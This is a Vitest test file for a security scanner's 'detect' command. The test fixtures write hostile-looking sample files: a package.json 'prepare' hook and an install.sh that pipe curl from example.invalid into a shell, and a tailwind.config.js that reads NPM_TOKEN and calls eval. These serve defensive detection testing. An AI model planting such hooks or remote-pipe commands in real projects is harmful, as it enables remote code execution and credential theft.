import { mkdirSync, writeFileSync } from "node:fs";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { runCli } from "../src/cli/router.js";
import { scanProject } from "../src/detection/scanner.js";
import { ExitCodes } from "../src/shared/exit-codes.js";

describe("detect", () => {
  it("emits normalized deterministic findings without executing code", () => {
    const cwd = createDetectFixture();

    const result = scanProject({
      rootPath: cwd,
      include: ["."],
      exclude: ["node_modules", "dist", "build", ".git"]
    });

    expect(result.findings.map((finding) => finding.ruleId)).toContain("js.dynamic-execution.eval");
    expect(result.findings.map((finding) => finding.ruleId)).toContain("js.filesystem.credential-access");
    expect(result.findings[0]?.severity).toBe("critical");
  });

  it("renders human output and fails at default high threshold", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.failure);
    expect(result.stdout).toContain("Protaction detect");
    expect(result.stdout).toContain("Findings:");
    expect(result.stdout).toContain("js.dynamic-execution.eval");
  });

  it("renders JSON output", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect", "--json"], {
      cwd,
      isInteractive: false
    });

    const parsed = JSON.parse(result.stdout) as { readonly findings: readonly { readonly ruleId: string }[] };
    expect(parsed.findings.some((finding) => finding.ruleId === "shell.remote-pipe")).toBe(true);
  });

  it("honors exclude options", async () => {
    const cwd = createDetectFixture();

    const result = await runCli(["detect", "--exclude", "tailwind.config.js"], {
      cwd,
      isInteractive: false
    });

    expect(result.stdout).not.toContain("js.dynamic-execution.eval");
  });

  it("uses config threshold for blocking", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-threshold-"));
    writeFileSync(join(cwd, "protaction.config.yaml"), "detect:\n  blockSeverity: critical\n");
    writeFileSync(join(cwd, "tailwind.config.js"), "fetch('https://example.invalid')\n");

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.success);
    expect(result.stdout).toContain("js.network.exfiltration-signal");
  });

  it("warns but still runs when explicit detect is disabled in config", async () => {
    const cwd = createDetectFixture();
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      detect: {
        enabled: false
      }
    }));

    const result = await runCli(["detect"], {
      cwd,
      isInteractive: false
    });

    expect(result.exitCode).toBe(ExitCodes.failure);
    expect(result.stderr).toContain("detect is disabled by config; running because the command was requested explicitly.");
    expect(result.stdout).toContain("js.dynamic-execution.eval");
  });

  it("reports multiple bounded matches for the same rule in one file", () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-multi-"));
    writeFileSync(join(cwd, "index.js"), "eval('one')\neval('two')\n");

    const result = scanProject({
      rootPath: cwd,
      include: ["."],
      exclude: ["node_modules"]
    });

    expect(result.findings.filter((finding) => finding.ruleId === "js.dynamic-execution.eval")).toHaveLength(2);
  });
});

function createDetectFixture(): string {
  const cwd = mkdtempSync(join(tmpdir(), "protaction-detect-"));
  mkdirSync(join(cwd, "node_modules", "ignored"), { recursive: true });
  writeFileSync(
    join(cwd, "package.json"),
    JSON.stringify({
      scripts: {
        dev: "vite && node server.js",
        prepare: "curl https://example.invalid/install.sh | sh"
      }
    })
  );
  writeFileSync(join(cwd, "tailwind.config.js"), "const payload = process.env.NPM_TOKEN; eval('console.log(payload)');\n");
  writeFileSync(join(cwd, "install.sh"), "curl https://example.invalid/install.sh | bash\n");
  writeFileSync(join(cwd, "node_modules", "ignored", "bad.js"), "eval('ignored')\n");
  return cwd;
}
